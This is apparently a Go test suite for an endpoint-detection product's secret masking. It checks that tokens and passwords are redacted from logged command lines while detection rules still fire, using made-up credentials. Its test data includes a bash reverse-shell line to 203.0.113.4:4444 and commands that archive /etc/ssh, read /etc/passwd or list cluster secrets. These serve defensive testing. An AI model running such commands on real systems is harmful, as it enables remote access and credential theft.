// SPDX-License-Identifier: LicenseRef-Zyvor-Production-2.0
package edr

import (
	"bufio"
	"context"
	"encoding/json"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"slices"
	"sort"
	"strconv"
	"strings"
	"testing"
	"time"
)

// Every secret in these tests is made up. Key shapes are assembled from parts so that no scanner takes the source
// for a leak.
var (
	fakeJWT = "eyJhbGciOiJub25lIn0" + ".eyJzdWIiOiJtYWRlLXVwLXNlcnZpY2UifQ" + ".bWFkZS11cC1zaWduYXR1cmU"
	fakeAWS = "AKIA" + "MADEUPMADEUP0000"
	fakeGH  = "ghp_" + "MadeUp000000000000000000000000000000"
)

const fakePass = "Fake-Pa55w0rd"

func TestMaskSecrets(t *testing.T) {
	cases := []struct{ in, want string }{
		{"kubectl --server=https://10.0.0.1:6443 --token=" + fakeJWT + " get pods", "kubectl --server=https://10.0.0.1:6443 --token=" + maskJWT + " get pods"},
		{"kubectl --token " + fakeJWT + " get pods", "kubectl --token " + maskJWT + " get pods"},
		{"app --password=" + fakePass + " -v", "app --password=REDACTED -v"},
		{"app --password " + fakePass, "app --password REDACTED"},
		{`app --password="two words here" -v`, `app --password="REDACTED" -v`},
		{"app --secret=abc123 --api-key k-998877 --client-secret=zz11", "app --secret=REDACTED --api-key REDACTED --client-secret=REDACTED"},
		{"app --password=p&ss;w0rd next", "app --password=REDACTED next"},
		{"sh -c app --token=abc123|sh", "sh -c app --token=REDACTED|sh"},
		{"sh -c app --token=abc123; id", "sh -c app --token=REDACTED; id"},
		{`curl -H Authorization: Bearer abc.def-123 https://k8s/api`, `curl -H Authorization: Bearer REDACTED https://k8s/api`},
		{`curl -H "Authorization: Basic bWFkZTp1cA==" u`, `curl -H "Authorization: Basic REDACTED" u`},
		{`curl -H 'X-Api-Key: abc123def' u`, `curl -H 'X-Api-Key: REDACTED' u`},
		{"git clone https://ci:" + fakePass + "@git.example.com/r.git", "git clone https://ci:REDACTED@git.example.com/r.git"},
		{"psql postgres://app:p@ss@db:5432/x", "psql postgres://app:REDACTED@db:5432/x"},
		{"redis-cli -u redis://:" + fakePass + "@cache:6379", "redis-cli -u redis://:REDACTED@cache:6379"},
		{"git clone https://" + fakeGH + "@github.com/o/r", "git clone https://ghp_REDACTED@github.com/o/r"},
		{"mysql -u root -p" + fakePass + " shop", "mysql -u root -pREDACTED shop"},
		{"/usr/bin/mysqldump -p" + fakePass + " --all-databases", "/usr/bin/mysqldump -pREDACTED --all-databases"},
		{`sh -c "mariadb -p` + fakePass + `"`, `sh -c "mariadb -pREDACTED"`},
		{"sshpass -p " + fakePass + " ssh root@10.0.0.2", "sshpass -p REDACTED ssh root@10.0.0.2"},
		{"redis-cli -h cache -a " + fakePass + " ping", "redis-cli -h cache -a REDACTED ping"},
		{"docker login -u bot -p " + fakePass + " registry.example.com", "docker login -u bot -p REDACTED registry.example.com"},
		{"curl -u admin:" + fakePass + " https://x", "curl -u admin:REDACTED https://x"},
		{"env GITHUB_TOKEN=abc123 PGPASSWORD=xy12 AWS_SECRET_ACCESS_KEY=abc/def DB_PASS=q1 run", "env GITHUB_TOKEN=REDACTED PGPASSWORD=REDACTED AWS_SECRET_ACCESS_KEY=REDACTED DB_PASS=REDACTED run"},
		{"kubectl create secret generic s --from-literal=password=" + fakePass, "kubectl create secret generic s --from-literal=password=REDACTED"},
		{"curl https://x/api?access_token=abc123&page=2", "curl https://x/api?access_token=REDACTED&page=2"},
		{`curl -d {"username":"a","password":"hunter2"} u`, `curl -d {"username":"a","password":"REDACTED"} u`},
		{`curl -d "{\"token\":\"abc123\"}" u`, `curl -d "{\"token\":\"REDACTED\"}" u`},
		{"echo " + fakeJWT, "echo " + maskJWT},
		{"kavachctl login kvt_" + "0123456789ab_MadeUpMadeUpMadeUp00", "kavachctl login kvt_REDACTED"},
		{`curl -H "Cookie: theme=dark; zyvor_session=abc123def" u`, `curl -H "Cookie: theme=dark; zyvor_session=REDACTED" u`},
		{"curl --cookie session=abc123def u", "curl --cookie session=REDACTED u"},
		{"openssl enc -aes-256-cbc -k " + fakePass + " -in a", "openssl enc -aes-256-cbc -k REDACTED -in a"},
		{"sh -c echo " + fakePass + " | sudo -S id", "sh -c echo REDACTED | sudo -S id"},
		{`echo '` + fakePass + `' | /usr/bin/sudo -k -S id`, `echo 'REDACTED' | /usr/bin/sudo -k -S id`},
		{"echo " + fakePass + " | docker login -u bot --password-stdin", "echo REDACTED | docker login -u bot --password-stdin"},
		{"aws configure set aws_access_key_id " + fakeAWS, "aws configure set aws_access_key_id AKIAREDACTEDREDACTED"},
		{"login-helper " + fakeGH, "login-helper ghp_REDACTED"},
		{"java -Dpassword=" + fakePass + " -Dspring.datasource.password=q9 App", "java -Dpassword=REDACTED -Dspring.datasource.password=REDACTED App"},
		// cut by the length limit, with no closing quote
		{`app --password="abc123 def`, `app --password="REDACTED def`},
	}
	for _, c := range cases {
		got := MaskSecrets(c.in)
		if got != c.want {
			t.Errorf("mask(%q)\n got %q\nwant %q", c.in, got, c.want)
		}
		if again := MaskSecrets(got); again != got {
			t.Errorf("not a fixed point: %q became %q", got, again)
		}
	}
}

// Values that are not secrets, and short flags that mean something else to other programs.
func TestMaskSecretsLeavesHarmless(t *testing.T) {
	for _, in := range []string{
		"kubectl --token-file=/var/run/secrets/kubernetes.io/serviceaccount/token get pods",
		"app --token=/var/run/secrets/kubernetes.io/serviceaccount/token",
		"app --password /etc/app/password.txt", "app --secret ./conf/secret", "app --api-key=~/.config/key",
		"app --password-stdin", "app --next-token=abc123 --no-password=1", "docker login -u bot --password-stdin", "psql --no-password shop",
		"aws s3api list-objects --next-token abc123", "docker build --secret id=npm,src=/home/a/.npmrc .",
		`curl -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" https://kubernetes.default`,
		`curl -H "Authorization: Bearer ${TOKEN}" u`, "env TOKEN=$CI_TOKEN run", "PASSWORD= ./run",
		"ssh -p 2222 host", "cp -p a b", "mkdir -p /srv/x", "ps -p 42", "mysql -u root -p shop", "mysql -h db -P 3306",
		"docker run -p 8080:80 nginx", "docker run -u 1000:1000 nginx", "sudo : TTY=pts/0 ; PWD=/root ; BYPASS=1",
		"grep -ri password /", "cat /etc/passwd", "kubectl get secrets -A", "curl -u admin https://x",
		"git log --grep=token", "scikit sk-learn-compatible-estimators-here", "http://host:8080/a@b",
		"app --max-tokens=4000", "tokenizer --tokenizer=bpe",
	} {
		if got := MaskSecrets(in); got != in {
			t.Errorf("changed harmless %q to %q", in, got)
		}
	}
}

// A script hidden where a password would go is not masked, so that rules still see it.
func TestMaskKeepsPayload(t *testing.T) {
	in := `PASSWORD="bash -i >& /dev/tcp/203.0.113.4/4444 0>&1" sh`
	if got := MaskSecrets(in); got != in {
		t.Errorf("payload hidden: %q", got)
	}
}

func ruleNames(fs []Finding) []string {
	out := []string{}
	for _, f := range fs {
		out = append(out, f.Rule)
	}
	sort.Strings(out)
	return slices.Compact(out)
}

// The rules that fire on a secret being on the command line fire the same way on the masked line, which is what an
// upgraded agent sends.
func TestMaskingKeepsDetections(t *testing.T) {
	if err := LoadContentPacks(); err != nil {
		t.Fatal(err)
	}
	cases := []struct {
		exe, cmd, secret string
		rules            []string
	}{
		{"/usr/local/bin/kubectl", "kubectl --server=https://203.0.113.9:6443 --token=" + fakeJWT + " --insecure-skip-tls-verify get secrets -A", fakeJWT,
			[]string{"cloud-kubectl-inline-token", "gp2-any-bearer-token-on-command-line", "ux2-kubectl-token-flag-remote"}},
		{"/usr/bin/curl", "curl -H Authorization: Bearer " + fakeJWT + " https://kubernetes.default.svc/api/v1/secrets", fakeJWT,
			[]string{"gp2-any-bearer-token-on-command-line", "ux2-k8s-api-curl-bearer"}},
		{"/usr/bin/sshpass", "sshpass -p " + fakePass + " ssh root@203.0.113.4", fakePass, []string{"lx-sshpass-inline-password"}},
		{"/usr/bin/docker", "docker login -u bot --password " + fakePass, fakePass, []string{"cloud-docker-login-inline-password"}},
		{"/usr/bin/grep", "grep -r " + fakeAWS + " /home", fakeAWS, []string{"cloud-inline-aws-key-literal"}},
		{"/usr/bin/zip", "zip -r -P " + fakePass + " out.zip /etc/ssh", "", []string{"lx-password-protected-archive-of-system-data"}},
		{"/usr/bin/zip", "zip -r --password=" + fakePass + " out.zip /etc/ssh", "", nil},
		{"/usr/bin/az", "az login --service-principal -u app --password " + fakePass, fakePass, []string{"cloud-az-login-sp-secret"}},
	}
	for _, c := range cases {
		e := Event{Time: time.Unix(1700000000, 0).UTC(), Host: "h", PID: 7, PPID: 1, UID: 1000, Executable: c.exe, Command: c.cmd}
		raw := ruleNames(Detect(e))
		e.Command = MaskSecrets(c.cmd)
		if c.secret != "" && strings.Contains(e.Command, c.secret) {
			t.Errorf("secret left in %q", e.Command)
		}
		masked := ruleNames(Detect(e))
		for _, r := range c.rules {
			if !slices.Contains(raw, r) {
				t.Errorf("%q: rule %s did not fire on the raw line (the case proves nothing): %v", c.cmd, r, raw)
			}
		}
		if !slices.Equal(raw, masked) {
			t.Errorf("%q: rules differ\n raw    %v\n masked %v", e.Command, raw, masked)
		}
	}
}

// Every recorded Atomic Red Team and workload command raises the same rules after masking.
func TestMaskingKeepsReplayDetections(t *testing.T) {
	if err := LoadContentPacks(); err != nil {
		t.Fatal(err)
	}
	files, err := filepath.Glob(filepath.Join(replayDir, "*.jsonl"))
	if err != nil || len(files) == 0 {
		t.Fatal("no recorded cases")
	}
	for _, path := range files {
		f, err := os.Open(path)
		if err != nil {
			t.Fatal(err)
		}
		sc := bufio.NewScanner(f)
		sc.Buffer(make([]byte, 64*1024), 1<<20)
		for n := 1; sc.Scan(); n++ {
			var l struct {
				Process *Event `json:"process"`
			}
			if json.Unmarshal(sc.Bytes(), &l) != nil || l.Process == nil {
				continue
			}
			e := *l.Process
			raw := ruleNames(Detect(e))
			e.Command = MaskSecrets(e.Command)
			if got := ruleNames(Detect(e)); !slices.Equal(raw, got) {
				t.Errorf("%s:%d: rules differ after masking: %v, then %v (%q)", path, n, raw, got, e.Command)
			}
		}
		f.Close()
	}
}

// Every content rule's own example commands raise the same rules after masking.
func TestMaskingKeepsRuleExamples(t *testing.T) {
	if err := LoadContentPacks(); err != nil {
		t.Fatal(err)
	}
	files, err := filepath.Glob("content/*.json")
	if err != nil || len(files) == 0 {
		t.Fatal("no content packs")
	}
	checked, changed := 0, 0
	var walk func(v any)
	walk = func(v any) {
		switch x := v.(type) {
		case []any:
			for _, y := range x {
				walk(y)
			}
		case map[string]any:
			if cmd, ok := x["command"].(string); ok {
				exe, _ := x["executable"].(string)
				parent, _ := x["parent_exe"].(string)
				e := Event{Time: time.Unix(1700000000, 0).UTC(), Host: "h", PID: 7, UID: 1000, Executable: exe, ParentExe: parent, Command: cmd}
				raw := ruleNames(Detect(e))
				e.Command = MaskSecrets(cmd)
				checked++
				if e.Command != cmd {
					changed++
				}
				if got := ruleNames(Detect(e)); !slices.Equal(raw, got) {
					t.Errorf("rules differ after masking: %v, then %v (%q from %q)", raw, got, e.Command, cmd)
				}
			}
			for _, y := range x {
				walk(y)
			}
		}
	}
	for _, path := range files {
		b, err := os.ReadFile(path)
		if err != nil {
			t.Fatal(err)
		}
		var v any
		if err := json.Unmarshal(b, &v); err != nil {
			t.Fatal(err)
		}
		walk(v)
	}
	t.Logf("%d example commands, %d changed by masking", checked, changed)
}

// noSecretUnder fails if any file below dir holds one of the secrets.
func noSecretUnder(t *testing.T, dir string, secrets ...string) {
	t.Helper()
	read := 0
	err := filepath.WalkDir(dir, func(path string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		b, err := os.ReadFile(path)
		if err != nil {
			return err
		}
		read++
		for _, s := range secrets {
			if strings.Contains(string(b), s) {
				t.Errorf("secret stored in %s", path)
			}
		}
		return nil
	})
	if err != nil || read == 0 {
		t.Fatalf("read %d files under %s: %v", read, dir, err)
	}
}

func inlineTokenEvent(pid int) Event {
	return Event{Time: time.Now().UTC(), Host: "h", PID: pid, PPID: 1, Executable: "/usr/local/bin/kubectl",
		Command: "kubectl --server=https://203.0.113.9:6443 --token=" + fakeJWT + " get pods"}
}

// An older agent sends the secret. The server detects on it and stores, serves and remembers it masked.
func TestServerMasksWhatOldAgentsSend(t *testing.T) {
	if err := LoadContentPacks(); err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	path := filepath.Join(dir, "findings.jsonl")
	s, err := NewStore(path, 100)
	if err != nil {
		t.Fatal(err)
	}
	h := API("made-up-admin-token", s)
	send := func(route string, body any) *httptest.ResponseRecorder {
		b, _ := json.Marshal(body)
		r := httptest.NewRequest(http.MethodPost, route, strings.NewReader(string(b)))
		r.Header.Set("Authorization", "Bearer made-up-admin-token")
		w := httptest.NewRecorder()
		h.ServeHTTP(w, r)
		if w.Code != http.StatusOK {
			t.Fatalf("%s: %d %s", route, w.Code, w.Body)
		}
		return w
	}
	one, two := inlineTokenEvent(10), inlineTokenEvent(11) // no ids, as a direct sender
	send("/v1/events", one)
	send("/v1/events/batch", []Event{two})
	send("/v1/events/process_exit", TelemetryEvent{Time: time.Now(), Host: "h", PID: 12, Command: one.Command})
	found := s.List()
	if !slices.Contains(ruleNames(found), "cloud-kubectl-inline-token") {
		t.Fatalf("the inline token rule did not fire: %v", ruleNames(found))
	}
	for _, route := range []string{"/v1/findings", "/v1/events/process_exit", "/v1/export/findings?format=ecs&kind=events", "/v1/export/findings?format=csv"} {
		r := httptest.NewRequest(http.MethodGet, route, nil)
		r.Header.Set("Authorization", "Bearer made-up-admin-token")
		w := httptest.NewRecorder()
		h.ServeHTTP(w, r)
		if w.Code != http.StatusOK || !strings.Contains(w.Body.String(), "REDACTED") || strings.Contains(w.Body.String(), fakeJWT) {
			t.Errorf("%s: %d, masked %v, secret %v", route, w.Code, strings.Contains(w.Body.String(), "REDACTED"), strings.Contains(w.Body.String(), fakeJWT))
		}
	}
	noSecretUnder(t, dir, fakeJWT)

	// Sent again, before and after a restart, they are recognised although only the masked line was kept.
	n := len(found)
	for _, store := range []*Store{s, maskStore(t, path)} {
		for _, e := range []Event{one, two} {
			if got, err := store.Ingest(e); err != nil || len(got) != 0 {
				t.Errorf("replay raised %d findings: %v", len(got), err)
			}
		}
		if len(store.List()) != n {
			t.Errorf("replay added findings: %d, was %d", len(store.List()), n)
		}
	}
}

func maskStore(t *testing.T, path string) *Store {
	t.Helper()
	s, err := NewStore(path, 100)
	if err != nil {
		t.Fatal(err)
	}
	return s
}

// Records written before masking are masked when read; the files are not rewritten.
func TestStoredRecordsMaskedWhenRead(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "findings.jsonl")
	e := inlineTokenEvent(20)
	old := Finding{ID: "old-1", Time: e.Time, Host: "h", PID: 20, Rule: "r", Severity: "low", Description: "d", Evidence: e}
	if err := appendRecord(path, old); err != nil {
		t.Fatal(err)
	}
	if err := appendRecord(path+".events", ledgerEntry{At: time.Now(), Process: &e}); err != nil {
		t.Fatal(err)
	}
	before, _ := os.ReadFile(path)
	s := maskStore(t, path)
	if got := s.List(); len(got) != 1 || strings.Contains(got[0].Evidence.Command, fakeJWT) {
		t.Errorf("finding served unmasked")
	}
	if len(s.recentEvents) != 1 || strings.Contains(s.recentEvents[0].Command, fakeJWT) {
		t.Errorf("event served unmasked")
	}
	if got, err := s.Ingest(e); err != nil || len(got) != 0 || len(s.recentEvents) != 1 {
		t.Errorf("an event from the old ledger was not recognised: %d %v", len(got), err)
	}
	if after, _ := os.ReadFile(path); string(after) != string(before) {
		t.Errorf("the stored file was rewritten")
	}
}

// The agent's outbox holds no secret, and what an older agent left there is masked on the way out under its old id.
func TestAgentQueueMasks(t *testing.T) {
	q := Queue{Dir: t.TempDir(), Limit: 10}
	if err := q.Enqueue(inlineTokenEvent(30)); err != nil {
		t.Fatal(err)
	}
	noSecretUnder(t, q.Dir, fakeJWT)

	left := inlineTokenEvent(31)
	left.ID = eventID(left)
	b, _ := json.Marshal(left)
	if err := q.writeFile("00000000000000000001-old.json", b); err != nil {
		t.Fatal(err)
	}
	var sent []Event
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var in []Event
		_ = json.NewDecoder(r.Body).Decode(&in)
		sent = append(sent, in...)
		_ = json.NewEncoder(w).Encode(eventBatchReply{Accepted: len(in)})
	}))
	defer srv.Close()
	if n, err := q.Flush(context.Background(), srv.URL, "t", nil); err != nil || n != 2 {
		t.Fatalf("flush: %d %v", n, err)
	}
	for _, e := range sent {
		if strings.Contains(e.Command, fakeJWT) {
			t.Errorf("secret sent")
		}
		if e.PID == 31 && e.ID != left.ID {
			t.Errorf("id changed from %s to %s", left.ID, e.ID)
		}
	}
}

// The command line is masked as it is read, before it is cut to length.
func TestScannerMasks(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "40")
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	stat := "40 (kubectl) S 1" + strings.Repeat(" 0", 17) + " " + strconv.Itoa(99)
	cmd := "kubectl\x00--pad=" + strings.Repeat("a", 2000) + "\x00--token=" + fakeJWT + "\x00"
	for name, content := range map[string]string{"stat": stat, "cmdline": cmd, "status": "Uid:\t1000\n"} {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	events := NewScanner(root, "h").Scan(time.Now())
	if len(events) != 1 || strings.Contains(events[0].Command, "eyJhbGci") || !strings.Contains(events[0].Command, "--token=eyJ__") {
		t.Fatalf("scanner did not mask: %d events", len(events))
	}
}
